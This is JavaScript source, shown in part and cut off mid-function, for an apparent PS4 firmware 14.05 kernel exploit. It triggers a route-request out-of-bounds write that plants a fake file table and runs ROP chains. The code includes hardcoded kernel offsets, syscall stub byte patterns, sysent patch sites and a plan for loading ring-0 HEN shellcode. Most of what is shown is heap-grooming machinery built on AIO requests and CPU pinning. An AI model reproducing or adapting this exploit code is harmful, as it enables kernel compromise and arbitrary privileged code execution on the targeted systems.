/*
 * Route A exact-size OOB consumer for PS4 14.05.
 *
 * The route capture showed the global IPv6 route's GATEWAY+8 byte is 0xfe.
 * An exact 0x200-byte RTM_GET request with flags DST|IFP|AUTHOR and a user
 * AUTHOR aligned to GATEWAY+8 therefore has:
 *   first pass  0x148
 *   second pass 0x238
 *   OOB         0x38 at request offsets 0x200..0x237
 * sourced from request offsets 0x188..0x1bf.
 *
 * The OOB payload points fd_ofiles at a user fake fd array and installs fd19
 * as a fake file.  A shortened libkernel_web sigsetjmp saves the read root's
 * kernel frame; repeated identical reads with shortened siglongjmp run small
 * ROP chains that read td->td_proc->p_fd, restore fd_ofiles/fd_ofileflags via
 * memcpy, and return through the saved frame.
 *
 * dry=1 runs only the userland preflight checks and builds/logs the exact
 * request; it sends no route request and triggers no OOB.
 */
import {
  HEN_SC_HEX,
  HEN_SC_LEN,
  HEN_SC_SIGIL_PLACEHOLDER,
  HEN_SC_STOCK_FIELDS_PLACEHOLDER,
  HEN_SC_STOCK_SYSCALL_PLACEHOLDER,
  HEN_SC_HENBASE_PLACEHOLDER
} from "./hen1405_sc.js?v=sc2";

let aioProbeState = null;
let umaState = null;
let umaKeepRoute = false;
let umaDrainExtra = 0;
let umaKqFindAdjacent = false;
/* Kqueue mode owns a prefilled pipe for the whole page/module instance.  It is
   created before UMA calibration so its allocations cannot perturb the
   calibrated 0x200 bucket, then reused by the owner-triggered exact run. */
let kqPipe = null;

export async function runRouteOob1405(env, opts) {
  const P = env.P || env.params || new URLSearchParams(location.search);
  const rawReport = env.report || function (s) { try { console.log(s); } catch (_) {} };
  /* During the kqueue sequence, reports are buffered across the fresh UMA
     calibration and all later KQ ROP triggers (exact, stages, KARW,
     repair, gate, close).  sendBeacon and the browser machinery behind it
     can allocate 0x200 objects on the pinned CPU; a report between KQ
     triggers can repopulate the per-CPU cache and destabilize the next
     trigger.  Fail paths flush immediately; success flushes at the end. */
  let deferKqReports = false;
  const kqDeferredReports = [];
  const report = function (s) {
    if (deferKqReports) {
      kqDeferredReports.push(String(s));
      return;
    }
    rawReport(s);
  };
  const flushKqReports = function () {
    if (!deferKqReports) return;
    deferKqReports = false;
    const pending = kqDeferredReports.splice(0);
    for (let i = 0; i < pending.length; i++) rawReport(pending[i]);
  };
  const kqTraceLevel = (function () {
    const n = parseInt(P.get("kqtrace") || "0", 10);
    return (isFinite(n) && n > 0) ? n : 0;
  })();
  /* Diagnostic only: push the pending KQ reports at a stage checkpoint while
     keeping deferKqReports set, so later reports are buffered again until the
     next checkpoint. */
  const traceKqNow = function (level) {
    if (!kqTraceLevel || kqTraceLevel < level || !deferKqReports) return;
    const pending = kqDeferredReports.splice(0);
    for (let i = 0; i < pending.length; i++) rawReport(pending[i]);
  };
  const alloc = env.alloc;
  const sc = env.sc;
  const p = env.p;
  const U64 = env.U64 || env.int64;
  const base = env.libkernelBase;
  const dry = (opts && opts.forceDry === true) || P.get("dry") === "1";
  const wpRequested = P.get("wp") === "1";
  const rootRequested = P.get("root") === "1" ||
    P.get("rootonly") === "1";
  /* Root-only mode never runs the HEN gate arm/shellcode, even if a stale
     query carries hen=1. */
  const henRequested = P.get("hen") === "1" && !rootRequested;
  const elfldrRequested = P.get("elfldr") === "1";
  const notifyRequested = P.get("notify") === "1";
  const kqRequested = P.get("kq") === "1";
  /* Buffer every report from the start of an exact KQ run through repair.
     The pre-UMA preflight reports previously went out live immediately before
     calibration; sendBeacon/network allocations on the pinned CPU can disturb
     UMA probes/mapping.  Fail paths flush, and release at repair/end. */
  if (!dry && kqRequested) deferKqReports = true;
  const autoPre = P.get("autopre") === "1";
  const fdAllow = P.get("fdallow") === "1";
  const aioRequested = P.get("aio") === "1" || P.get("aioProbe") === "1";
  const aioReuseRequested = P.get("reuse") === "1";
  const aioRequestedN = Math.max(1,
    Math.min(128, parseInt(P.get("aioN") || "64", 10) || 64));
  /* Early-stop mapping was an experiment: it changes the per-CPU 0x200 cache
     state before the exact KQ placement (which assumes the full mapping
     sequence) and the mxxs2wl7 run ended in a kernel page fault.  Keep it
     strictly opt-in for diagnostics; default back to the proven full map. */
  const earlyStopEnabled = P.get("earlystop") === "1";
  const aioActive = aioRequested;
  const AIO_SUBMIT_RVA = 0x2bde0;  /* sys669 aio_submit stub */
  const AIO_POLL_RVA = 0x2d730;    /* sys664 aio_multi_poll stub */
  const AIO_DELETE_RVA = 0x2cca0;  /* sys662 aio_delete stub */
  const AIO_COUNT = 12;            /* 12 * 0x28 = 0x1e0 -> 0x200 malloc zone */
  const AIO_BYTES = AIO_COUNT * 0x28;
  const AIO_SUBMIT_BYTES = [0x48, 0xc7, 0xc0, 0x9d, 0x02, 0x00, 0x00,
                            0x49, 0x89, 0xca, 0x0f, 0x05];
  const AIO_POLL_BYTES = [0x48, 0xc7, 0xc0, 0x98, 0x02, 0x00, 0x00,
                          0x49, 0x89, 0xca, 0x0f, 0x05];
  const AIO_DELETE_BYTES = [0x48, 0xc7, 0xc0, 0x96, 0x02, 0x00, 0x00,
                            0x49, 0x89, 0xca, 0x0f, 0x05];
  const AIO_POLL_TIMEOUT_MS = 600;
  const AIO_POLL_INTERVAL_MS = 10;
  const UMA_MAX_BATCHES = 512;
  const UMA_MAX_PROBES = 400;
  const UMA_MAP_ATTEMPTS = 8;
  const CPU_GET_RVA = 0x2ba70;   /* sys487 cpuset_getaffinity */
  const CPU_SET_RVA = 0x2bd00;   /* sys488 cpuset_setaffinity */
  const CPU_GET_BYTES = [0x48, 0xc7, 0xc0, 0xe7, 0x01, 0x00, 0x00,
                         0x49, 0x89, 0xca, 0x0f, 0x05];
  const CPU_SET_BYTES = [0x48, 0xc7, 0xc0, 0xe8, 0x01, 0x00, 0x00,
                         0x49, 0x89, 0xca, 0x0f, 0x05];
  /* The HEN table RVAs are relative to the kernel base that the 14.04/14.05
     patch tables use (ELF VA 0x800000), while the OOB kbase is ELF VA 0
     (the base whose saved read-root RVA is 0xa0b21d). */
const HEN_BASE_BIAS = 0x800000;
/* Plain cli;ret / sti;ret gadgets in the 14.05 image (not HEN patch sites). */
const HEN_CLI_RVA = 0x956de8;
const HEN_STI_RVA = 0x93cbf9;

/* Built-in 14.05 kexec-gate constants for the ELFDR-only path. These are the
   same values as fw14_patch_kexec_1405.js, but keeping them local means the
   ELFDR run does not load/validate the full 28-site HEN table before the
   sensitive KQ exact. Runtime stock/invariant/post-write checks still run. */
const GATE_KEXEC_RVA = 0x171066;
const GATE_INVARIANTS = [
  [0x1c0, "0f01f86548892425"],
  [0x1c8, "a8020000"],
  [0x171066, "ff26"]
];
const GATE_SYSENT_SITES = [
  [0x1102d80, "00000000", "02000000"],
  [0x1102d88, null, null],
  [0x1102dac, "04000000", "01000000"]
];

/* 14.05 HEN ring-0 patch blob (experimental-hen/hen1405_sc.js), generated
   from the 25 TEXT_SITES in fw14_patch_kexec_1405.js by
   tools/gen_hen1405_shellcode.py.

   This follows ufm42/wobkot src/ps4/impl.js post_jailbreak():
     - temporarily arm sysent[661] with sy_args=2 and sy_call = ff26
       (`jmp qword ptr [rsi]`), whose argument 0 is the executable room;
     - create a jitshm mapping and mmap it at 0x9_20100000 (MAP_SHARED|
       MAP_FIXED), then copy the blob there;
     - invoke the libkernel syscall-661 kexec stub with that room address;
     - the blob writes the 25 text sites + sysent[11] (the permanent HEN
       kexec gate), restores sysent[661] to its stock fields and returns;
     - the route path then loads HEN 14.05 through the H4 loader.

   Byte layout:
     0x000: blob (3104 bytes), stock checks + HEN writes + sysent[661] restore
     0xbfc: embedded stock sysent[661] fields, sy_call, and caller henBase
     0x1000: completion sigil (0x600d600d success / 0x0badf00d fail)
   The room is mapped with jitshm_create + mmap (wobkot's KEXEC_MAP), with
   an anonymous fallback only if jitshm is unavailable. */
const HEN_SC_ROOM_SIZE = 0x4000;
const HEN_SC_SIGIL_OFF = 0x1000;
const HEN_SC_SIGIL = 0x600d600d;
const HEN_SC_SIGIL_FAIL = 0x0badf00d;
const HEN_JITSHM_STUB_RVA = 0x2d7b0;
const HEN_KEXEC_STUB_RVA = 0x2cb40; /* libkernel_web syscall 661 kexec stub */
const HEN_KEXEC_STUB_PATTERN = [
  0x48, 0xc7, 0xc0, 0x95, 0x02, 0x00, 0x00,
  0x49, 0x89, 0xca, 0x0f, 0x05
];
const HEN_SYSENT661_RVA = 0x110a760; /* sysent 0x1102b70 + 661*0x30 */
const HEN_KEXEC_MAP_LO = 0x20100000;
const HEN_KEXEC_MAP_HI = 9;

  const SYS_read = 3, SYS_write = 4, SYS_close = 6, SYS_getpid = 20,
        SYS_getuid = 24, SYS_geteuid = 25,
        SYS_recvfrom = 29,
        SYS_socket = 97, SYS_pipe = 42, SYS_kqueue = 362, SYS_kevent = 363,
        SYS_alt253 = 253,
        /* sys585 = is_in_sandbox: kernel handler compares fdp->fd_rdir (+0x18)
           with rootvnode and returns 1 (sandboxed) or 0 (not sandboxed). */
        SYS_sandbox585 = 585;
  const NUMS = [SYS_read, SYS_write, SYS_close, SYS_getpid, SYS_recvfrom,
                SYS_socket];
  if (kqRequested) NUMS.push(SYS_pipe, SYS_kqueue, SYS_kevent);
  if (rootRequested) NUMS.push(SYS_getuid, SYS_geteuid,
    SYS_sandbox585, SYS_alt253);
  /* fstat is syscall 189 at 0x2bfe0 (2 args, EBADF=9 on invalid fd).
     The fcntl-based scans were unreliable in WebContent: the named-map
     fcntl stub (0x2ce50/658) missed open fds, and standard 92 at 0x2b640
     returned EINVAL for F_GETFD. getdtablesize is syscall 89 at 0x2bb10;
     0x2b520 is getegid (43). */
  const FSTAT_RVA = 0x2bfe0, POLL_RVA = 0x2cce0,
        GETDTABLESIZE_RVA = 0x2bb10;
  const F_GETFD = 1, FD_SCAN_MAX = 127;

  /* Set until the kqueue exact is about to send the OOB route request.  Any
     earlier failure is safe to report as pre-OOB to the page; after the
     verify1 success the OOB may have been written, so never mark it safe. */
  let kqExactPreOob = !!(kqRequested && !dry);
  function fail(msg) {
    if (kqTraceLevel >= 3) {
      try { rawReport("OOB KQ FAIL " + String(msg)); } catch (_) {}
    }
    flushKqReports();
    report("OOB ABORT: " + String(msg));
    const r = { ok: false, reason: String(msg) };
    if (dry) r.dry = true;
    if (kqExactPreOob) r.kqPreOob = 1;
    return r;
  }

  if (!alloc || !sc || !p || !U64 || !base)
    return fail("missing env APIs");

  if (elfldrRequested && !kqRequested)
    return fail("elfldr mode requires kq=1");
  if (notifyRequested && !kqRequested)
    return fail("notify mode requires kq=1");
  if (henRequested && (elfldrRequested || notifyRequested))
    return fail("hen and elfldr/notify are mutually exclusive");
  if (elfldrRequested && notifyRequested)
    return fail("elfldr and notify are mutually exclusive");

  env.seedStubs(NUMS);
  const missing = NUMS.filter(function (n) { return !env.stubFor(n); });
  if (missing.length)
    return fail("missing libkernel stubs " + missing.join(","));
  if (kqRequested && !(aioRequested && aioReuseRequested))
    return fail("kq mode requires aio=1&reuse=1 for UMA placement");

  const A = function (off) { return base.add32(off); };
  const hex = function (v) {
    if (v && typeof v === "object" && v.low !== undefined) {
      if ((v.hi >>> 0) === 0) return "0x" + (v.low >>> 0).toString(16);
      return "0x" + (v.hi >>> 0).toString(16) + (v.low >>> 0).toString(16).padStart(8, "0");
    }
    return "0x" + (Number(v) >>> 0).toString(16);
  };
  const Q = function (lo, hi) { return new U64((lo >>> 0), (hi >>> 0)); };
  const putQ = function (dv, off, v) {
    let lo, hi;
    if (v && typeof v === "object" && v.low !== undefined) {
      lo = v.low >>> 0; hi = v.hi >>> 0;
    } else {
      const n = Number(v) || 0;
      lo = (n % 4294967296) >>> 0;
      hi = Math.floor(n / 4294967296) >>> 0;
    }
    dv.setUint32(off, lo, true);
    dv.setUint32(off + 4, hi, true);
  };
  const getQ = function (buf, off) {
    return Q(buf.dv.getUint32(off, true), buf.dv.getUint32(off + 4, true));
  };
  const sameAddr = function (a, b) {
    return (a.low >>> 0) === (b.low >>> 0) && (a.hi >>> 0) === (b.hi >>> 0);
  };
  const fdList = function (a) {
    if (!a || !a.length) return "none";
    if (a.length <= 32) return a.join(",");
    return a.slice(0, 32).join(",") + ",...(+ " + (a.length - 32) + ")";
  };
  const stubBytesOk = function (rva, want) {
    try {
      for (let i = 0; i < want.length; i++) {
        if ((p.read1(base.add32(rva + i)) & 0xff) !== want[i]) return false;
      }
      return true;
    } catch (_) { return false; }
  };
  const scanOpenFdsFstat = function () {
    const want = [0x48, 0xc7, 0xc0, 0xbd, 0x00, 0x00, 0x00,
                  0x49, 0x89, 0xca, 0x0f, 0x05];
    let stubOk = true;
    try {
      for (let i = 0; i < want.length; i++) {
        if ((p.read1(base.add32(FSTAT_RVA + i)) & 0xff) !== want[i]) {
          stubOk = false;
          break;
        }
      }
    } catch (_) { stubOk = false; }
    if (!stubOk || typeof env.callAddr !== "function")
      return { ok: false, open: [], high: [], reason: "fstat stub unavailable" };
    let statBuf;
    try { statBuf = env.alloc(0x200); }
    catch (e) {
      return { ok: false, open: [], high: [],
               reason: "fstat alloc: " + String(e) };
    }
    const open = [], high = [];
    const fn = base.add32(FSTAT_RVA);
    /* Invalid-fd probe: fstat must return EBADF for fd 999. */
    let probe;
    try { probe = env.callAddr(fn, [999, statBuf.at]); }
    catch (e) {
      return { ok: false, open: open, high: high,
               reason: "fstat probe call: " + String(e) };
    }
    const pv = (probe && typeof probe.i32 === "number") ? probe.i32 :
      ((probe && probe.low !== undefined) ? (probe.low | 0) : -1);
    if (pv === 0)
      return { ok: false, open: [], high: [],
               reason: "fstat probe fd999 reported open" };
    if (pv > 0)
      return { ok: false, open: [], high: [],
               reason: "fstat probe returned " + pv };
    {
      let e = -1;
      try { if (typeof env.errnoNow === "function") e = env.errnoNow(); } catch (_) {}
      if (e !== 9)
        return { ok: false, open: open, high: high,
                 reason: "fstat errno=" + e + " expected EBADF=9" };
    }
    for (let fd = 0; fd <= FD_SCAN_MAX; fd++) {
      let r;
      try { r = env.callAddr(fn, [fd, statBuf.at]); }
      catch (e) {
        return { ok: false, open: open, high: high,
                 reason: "fstat call: " + String(e) };
      }
      const v = (r && typeof r.i32 === "number") ? r.i32 :
        ((r && r.low !== undefined) ? (r.low | 0) : -1);
      if (v === 0) {
        open.push(fd);
        if (fd >= 20) high.push(fd);
      } else if (v < 0) {
        let e = -1;
        try { if (typeof env.errnoNow === "function") e = env.errnoNow(); } catch (_) {}
        if (e !== 9)
          return { ok: false, open: open, high: high,
                   reason: "fstat fd=" + fd + " errno=" + e };
      } else {
        return { ok: false, open: open, high: high,
                 reason: "fstat fd=" + fd + " returned " + v };
      }
    }
    return { ok: true, open: open, high: high, reason: "" };
  };
  const scanOpenFdsPoll = function () {
    const want = [0x48, 0xc7, 0xc0, 0xd1, 0x00, 0x00, 0x00,
                  0x49, 0x89, 0xca, 0x0f, 0x05];
    let stubOk = true;
    try {
      for (let i = 0; i < want.length; i++) {
        if ((p.read1(base.add32(POLL_RVA + i)) & 0xff) !== want[i]) {
          stubOk = false;
          break;
        }
      }
    } catch (_) { stubOk = false; }
    if (!stubOk || typeof env.callAddr !== "function")
      return { ok: false, open: [], high: [], reason: "poll stub unavailable" };
    let buf;
    try { buf = env.alloc(129 * 8); }
    catch (e) {
      return { ok: false, open: [], high: [],
               reason: "poll alloc: " + String(e) };
    }
    for (let i = 0; i < 129; i++) {
      buf.dv.setInt32(i * 8, i < 128 ? i : 999, true);
      buf.dv.setUint16(i * 8 + 4, 0x0001, true);   /* POLLIN */
      buf.dv.setUint16(i * 8 + 6, 0, true);        /* revents */
    }
    const fn = base.add32(POLL_RVA);
    let r;
    try { r = env.callAddr(fn, [buf.at, 129, 0]); }
    catch (e) {
      return { ok: false, open: [], high: [],
               reason: "poll call: " + String(e) };
    }
    const v = (r && typeof r.i32 === "number") ? r.i32 :
      ((r && r.low !== undefined) ? (r.low | 0) : -1);
    if (v < 0) {
      let e = -1;
      try { if (typeof env.errnoNow === "function") e = env.errnoNow(); } catch (_) {}
      return { ok: false, open: [], high: [],
               reason: "poll errno=" + e };
    }
    const probe = buf.dv.getUint16(128 * 8 + 6, true);
    if ((probe & 0x0020) === 0) {
      return { ok: false, open: [], high: [],
               reason: "poll probe did not set POLLNVAL revents=0x" +
                 probe.toString(16) };
    }
    const open = [], high = [];
    for (let fd = 0; fd <= FD_SCAN_MAX; fd++) {
      const rev = buf.dv.getUint16(fd * 8 + 6, true);
      if ((rev & 0x0020) === 0) {
        open.push(fd);
        if (fd >= 20) high.push(fd);
      }
    }
    return { ok: true, open: open, high: high, reason: "" };
  };
  const scanOpenFds = function () {
    const f = scanOpenFdsFstat();
    if (f.ok) return f;
    const pl = scanOpenFdsPoll();
    if (pl.ok) return pl;
    return { ok: false, open: [], high: [],
             reason: "fstat: " + (f.reason || "unavailable") +
                     "; poll: " + (pl.reason || "unavailable") };
  };
  /* Post-OOB diagnostic only.  The fake fd array has an entry only at fd19,
     so if the OOB replaced our fd table, fds 0..18 become EBADF.  If this
     probe still sees the pre-OOB low fds, our fd table was not the target.
     Never touch fd19 here: its entry is the fake file. */
  const probeLowFds = function (fds) {
    const want = [0x48, 0xc7, 0xc0, 0xbd, 0x00, 0x00, 0x00,
                  0x49, 0x89, 0xca, 0x0f, 0x05];
    let stubOk = true;
    try {
      for (let i = 0; i < want.length; i++) {
        if ((p.read1(base.add32(FSTAT_RVA + i)) & 0xff) !== want[i]) {
          stubOk = false;
          break;
        }
      }
    } catch (_) { stubOk = false; }
    if (!stubOk || typeof env.callAddr !== "function")
      return { ok: false, open: [], errs: [], reason: "fstat stub unavailable" };
    let statBuf;
    try { statBuf = env.alloc(0x200); }
    catch (e) {
      return { ok: false, open: [], errs: [],
               reason: "fstat alloc: " + String(e) };
    }
    const fn = base.add32(FSTAT_RVA);
    let probe;
    try { probe = env.callAddr(fn, [999, statBuf.at]); }
    catch (e) {
      return { ok: false, open: [], errs: [],
               reason: "fstat probe call: " + String(e) };
    }
    const pv = (probe && typeof probe.i32 === "number") ? probe.i32 :
      ((probe && probe.low !== undefined) ? (probe.low | 0) : -1);
    if (pv === 0)
      return { ok: false, open: [], errs: [],
               reason: "fstat probe fd999 reported open" };
    if (pv > 0)
      return { ok: false, open: [], errs: [],
               reason: "fstat probe returned " + pv };
    {
      let e = -1;
      try { if (typeof env.errnoNow === "function") e = env.errnoNow(); } catch (_) {}
      if (e !== 9)
        return { ok: false, open: [], errs: [],
                 reason: "fstat errno=" + e + " expected EBADF=9" };
    }
    const open = [], errs = [];
    const seen = {};
    for (let i = 0; i < fds.length; i++) {
      const fd = fds[i];
      if (fd === 19 || seen[fd]) continue;
      seen[fd] = 1;
      let r;
      try { r = env.callAddr(fn, [fd, statBuf.at]); }
      catch (e) {
        errs.push("fd" + fd + ":call:" + String(e));
        continue;
      }
      const v = (r && typeof r.i32 === "number") ? r.i32 :
        ((r && r.low !== undefined) ? (r.low | 0) : -1);
      if (v === 0)
        open.push(fd);
      else if (v < 0) {
        let e = -1;
        try { if (typeof env.errnoNow === "function") e = env.errnoNow(); } catch (_) {}
        if (e !== 9) errs.push("fd" + fd + ":errno=" + e);
      } else
        errs.push("fd" + fd + ":v=" + v);
    }
    return { ok: true, open: open, errs: errs, reason: "" };
  };
  const aioRet32 = function (r) {
    if (r && typeof r.i32 === "number") return r.i32;
    if (r && r.low !== undefined) return r.low | 0;
    return -1;
  };
  const aioStubReady = function () {
    return stubBytesOk(AIO_SUBMIT_RVA, AIO_SUBMIT_BYTES) &&
           stubBytesOk(AIO_POLL_RVA, AIO_POLL_BYTES) &&
           stubBytesOk(AIO_DELETE_RVA, AIO_DELETE_BYTES);
  };
  const aioSnapshot = function () {
    if (!aioProbeState) return null;
    return { next: aioProbeState.next, held: aioProbeState.held,
             n: aioProbeState.n, hit: aioProbeState.hit ? 1 : 0 };
  };
  const aioAllocState = function (n) {
    if (!aioRequested || n <= 0) return null;
    if (!aioStubReady()) {
      report("OOB AIO ALLOC failed: sys669/sys664/sys662 stub unavailable");
      return null;
    }
    let req, ids, errs, states, idsAll;
    try {
      req = alloc(AIO_BYTES);
      ids = alloc(AIO_COUNT * 4);
      errs = alloc(AIO_COUNT * 4);
      states = alloc(AIO_COUNT * 4);
      idsAll = alloc(n * AIO_COUNT * 4);
    } catch (e) {
      report("OOB AIO ALLOC alloc failed: " + String(e));
      return null;
    }
    req.u8.fill(0);
    for (let i = 0; i < AIO_COUNT; i++)
      req.dv.setInt32(i * 0x28 + 0x20, -1, true);
    const submit = base.add32(AIO_SUBMIT_RVA);
    let held = 0, lastRet = 0, lastErr = -1, lastText = "";
    for (let k = 0; k < n; k++) {
      let r;
      try {
        r = env.callAddr(submit,
          [0x1002, req.at, AIO_COUNT, 3, ids.at]);
      } catch (e) {
        lastRet = -1; lastErr = -1; lastText = String(e);
        break;
      }
      const v = aioRet32(r);
      if (v !== 0) {
        lastRet = v;
        try { lastErr = env.errnoNow(); } catch (_) {}
        break;
      }
      for (let i = 0; i < AIO_COUNT; i++) {
        idsAll.dv.setUint32((k * AIO_COUNT + i) * 4,
          ids.dv.getUint32(i * 4, true), true);
      }
      held++;
    }
    if (!held) {
      report("OOB AIO ALLOC failed n=" + n + " ret=" + lastRet +
        " errno=" + lastErr + (lastText ? " text=" + lastText : ""));
      return null;
    }
    aioProbeState = { req: req, ids: ids, errs: errs, idsAll: idsAll,
      states: states, n: n, held: held, next: 0, hit: false,
      lastPollStates: null };
    report("OOB AIO ALLOC held=" + held + "/" + n +
      " count=" + AIO_COUNT + " bytes=0x" + AIO_BYTES.toString(16) +
      " next=0/" + held);
    return aioProbeState;
  };
  const aioPollIds = async function (idsIn, statesOut) {
    const deadline = Date.now() + AIO_POLL_TIMEOUT_MS;
    let lastStates = [];
    for (;;) {
      let r;
      try {
        r = env.callAddr(base.add32(AIO_POLL_RVA),
          [idsIn.at, AIO_COUNT, statesOut.at]);
      } catch (e) {
        return { ok: false, reason: "poll-call:" + String(e),
                 states: lastStates };
      }
      const v = aioRet32(r);
      if (v !== 0) {
        let e = -1;
        try { if (typeof env.errnoNow === "function") e = env.errnoNow(); } catch (_) {}
        return { ok: false, reason: "poll-ret=" + v + " errno=" + e,
                 states: lastStates };
      }
      lastStates = [];
      let allDone = true, badState = false;
      for (let i = 0; i < AIO_COUNT; i++) {
        const sv = statesOut.dv.getUint32(i * 4, true);
        lastStates.push(sv);
        if (sv === 3 || sv === 4) continue;
        allDone = false;
        if (sv !== 1 && sv !== 2) badState = true;
      }
      if (allDone) return { ok: true, states: lastStates };
      if (badState) return { ok: false, reason: "poll-states",
                            states: lastStates };
      if (Date.now() >= deadline) {
        return { ok: false, reason: "poll-timeout", states: lastStates };
      }
      await new Promise(function (resolve) {
        setTimeout(resolve, AIO_POLL_INTERVAL_MS);
      });
    }
  };
  const aioDeleteIds = function (idsIn, errsOut) {
    let r;
    try {
      r = env.callAddr(base.add32(AIO_DELETE_RVA),
        [idsIn.at, AIO_COUNT, errsOut.at]);
    } catch (e) {
      return { ok: false, reason: "delete-call:" + String(e), errs: [] };
    }
    const v = aioRet32(r);
    if (v !== 0) {
      let e = -1;
      try { if (typeof env.errnoNow === "function") e = env.errnoNow(); } catch (_) {}
      return { ok: false, reason: "delete-ret=" + v + " errno=" + e,
               errs: [] };
    }
    const errs = [];
    let bad = -1;
    for (let i = 0; i < AIO_COUNT; i++) {
      const ev = errsOut.dv.getUint32(i * 4, true);
      errs.push(ev);
      if (ev !== 0 && bad < 0) bad = i;
    }
    if (bad >= 0)
      return { ok: false, reason: "delete-errs", errs: errs };
    return { ok: true, errs: errs };
  };
  const aioPollNext = async function () {
    const st = aioProbeState;
    if (!st) return { ok: false, reason: "no-state", next: 0, held: 0 };
    if (st.hit)
      return { ok: true, skipped: true, next: st.next, held: st.held,
               states: [] };
    if (st.next >= st.held)
      return { ok: false, reason: "exhausted", next: st.next, held: st.held };
    const off = st.next * AIO_COUNT * 4;
    for (let i = 0; i < AIO_COUNT; i++) {
      st.ids.dv.setUint32(i * 4,
        st.idsAll.dv.getUint32(off + i * 4, true), true);
    }
    const p = await aioPollIds(st.ids, st.states);
    if (!p.ok)
      return { ok: false, reason: p.reason, states: p.states,
               next: st.next, held: st.held };
    st.lastPollStates = p.states;
    return { ok: true, skipped: false, states: p.states,
             next: st.next, held: st.held };
  };
  const aioDeleteNext = function () {
    const st = aioProbeState;
    if (!st) return { ok: false, reason: "no-state", next: 0, held: 0 };
    if (st.hit)
      return { ok: true, skipped: true, next: st.next, held: st.held,
               poll: [] };
    if (st.next >= st.held)
      return { ok: false, reason: "exhausted", next: st.next, held: st.held };
    const d = aioDeleteIds(st.ids, st.errs);
    if (!d.ok)
      return { ok: false, reason: d.reason, errs: d.errs,
               next: st.next, held: st.held,
               poll: st.lastPollStates || [] };
    const batch = st.next;
    st.next++;
    return { ok: true, skipped: false, batch: batch,
             next: st.next, held: st.held,
             poll: st.lastPollStates || [] };
  };
  const aioDrySelfTest = async function () {
    if (!aioRequested) return { ok: true, skipped: true };
    if (!aioStubReady())
      return { ok: false, reason: "aio stub unavailable" };
    let req, ids, errs, states;
    try {
      req = alloc(AIO_BYTES);
      ids = alloc(AIO_COUNT * 4);
      errs = alloc(AIO_COUNT * 4);
      states = alloc(AIO_COUNT * 4);
    } catch (e) {
      return { ok: false, reason: "dry alloc:" + String(e) };
    }
    req.u8.fill(0);
    for (let i = 0; i < AIO_COUNT; i++)
      req.dv.setInt32(i * 0x28 + 0x20, -1, true);
    let r;
    try {
      r = env.callAddr(base.add32(AIO_SUBMIT_RVA),
        [0x1002, req.at, AIO_COUNT, 3, ids.at]);
    } catch (e) {
      return { ok: false, reason: "dry submit-call:" + String(e) };
    }
    const sv = aioRet32(r);
    if (sv !== 0) {
      let e = -1;
      try { if (typeof env.errnoNow === "function") e = env.errnoNow(); } catch (_) {}
      return { ok: false, reason: "dry submit-ret=" + sv + " errno=" + e };
    }
    const poll = await aioPollIds(ids, states);
    if (!poll.ok)
      return { ok: false, reason: "dry " + poll.reason,
               states: poll.states };
    const del = aioDeleteIds(ids, errs);
    if (!del.ok)
      return { ok: false, reason: "dry " + del.reason,
               states: poll.states, errs: del.errs };
    return { ok: true, states: poll.states, errs: del.errs };
  };
  const umaSnapshot = function (st) {
    if (!st) return null;
    return { next: st.qpos, held: st.queue.length, n: st.poolN,
             hit: st.hit ? 1 : 0, d: st.d, phase: st.phase };
  };
  const umaSetAff = function (st, maskBuf) {
    try {
      return aioRet32(env.callAddr(base.add32(CPU_SET_RVA),
        [3, 1, Q(0xffffffff, 0xffffffff), 16, maskBuf.at]));
    } catch (_) { return -1; }
  };
  const umaApplyPin = function (st) {
    if (!st || !st.oneMask || st.core < 0) return false;
    return umaSetAff(st, st.oneMask) === 0;
  };
  const umaRestorePin = function (st) {
    if (!st || !st.origMask) return;
    try {
      env.callAddr(base.add32(CPU_SET_RVA),
        [3, 1, Q(0xffffffff, 0xffffffff), 16, st.origMask.at]);
    } catch (_) {}
  };
  const umaCopyIds = function (st, idx) {
    const off = idx * AIO_COUNT * 4;
    for (let i = 0; i < AIO_COUNT; i++)
      st.ids.dv.setUint32(i * 4,
        st.idsAll.dv.getUint32(off + i * 4, true), true);
  };
  const umaAllocBatch = function (st, enqueue) {
    if (!aioStubReady())
      return { ok: false, reason: "aio stub unavailable" };
    if (st.held >= st.capacity)
      return { ok: false, reason: "batch capacity " + st.capacity };
    let r;
    try {
      r = env.callAddr(base.add32(AIO_SUBMIT_RVA),
        [0x1002, st.req.at, AIO_COUNT, 3, st.ids.at]);
    } catch (e) {
      return { ok: false, reason: "submit-call:" + String(e) };
    }
    const v = aioRet32(r);
    if (v !== 0) {
      let e = -1;
      try { if (typeof env.errnoNow === "function") e = env.errnoNow(); } catch (_) {}
      return { ok: false, reason: "submit-ret=" + v + " errno=" + e };
    }
    const idx = st.held;
    const off = idx * AIO_COUNT * 4;
    for (let i = 0; i < AIO_COUNT; i++)
      st.idsAll.dv.setUint32(off + i * 4,
        st.ids.dv.getUint32(i * 4, true), true);
    st.valid[idx] = true;
    st.held++;
    if (enqueue) st.queue.push(idx);
    return { ok: true, index: idx };
  };
  const umaReplaceBatch = function (st, idx) {
    if (!aioStubReady())
      return { ok: false, reason: "aio stub unavailable" };
    if (idx < 0 || idx >= st.held)
      return { ok: false, reason: "bad replace index " + idx };
    let r;
    try {
      r = env.callAddr(base.add32(AIO_SUBMIT_RVA),
        [0x1002, st.req.at, AIO_COUNT, 3, st.ids.at]);
    } catch (e) {
      return { ok: false, reason: "replace-call:" + String(e) };
    }
    const v = aioRet32(r);
    if (v !== 0) {
      let e = -1;
      try { if (typeof env.errnoNow === "function") e = env.errnoNow(); } catch (_) {}
      return { ok: false, reason: "replace-ret=" + v + " errno=" + e };
    }
    const off = idx * AIO_COUNT * 4;
    for (let i = 0; i < AIO_COUNT; i++)
      st.idsAll.dv.setUint32(off + i * 4,
        st.ids.dv.getUint32(i * 4, true), true);
    st.valid[idx] = true;
    return { ok: true, index: idx };
  };
  const umaPollBatch = async function (st, idx) {
    if (!st || idx < 0 || idx >= st.held)
      return { ok: false, reason: "bad-batch-index:" + idx };
    umaCopyIds(st, idx);
    return await aioPollIds(st.ids, st.states);
  };
  const umaDeleteBatch = function (st, idx) {
    if (!st || idx < 0 || idx >= st.held)
      return { ok: false, reason: "bad-batch-index:" + idx, errs: [] };
    umaCopyIds(st, idx);
    const d = aioDeleteIds(st.ids, st.errs);
    if (d.ok) st.valid[idx] = false;
    return d;
  };
  const umaCalibrationAttempt = async function (attemptNo) {
    if (!aioRequested || !aioActive || !aioReuseRequested)
      return { ok: true, skipped: true };
    if (umaState && umaState.validated) {
      if (!umaApplyPin(umaState))
        return { ok: false, reason: "uma pin reapply failed", reused: 1,
                 cpu: umaState.core, d: umaState.d };
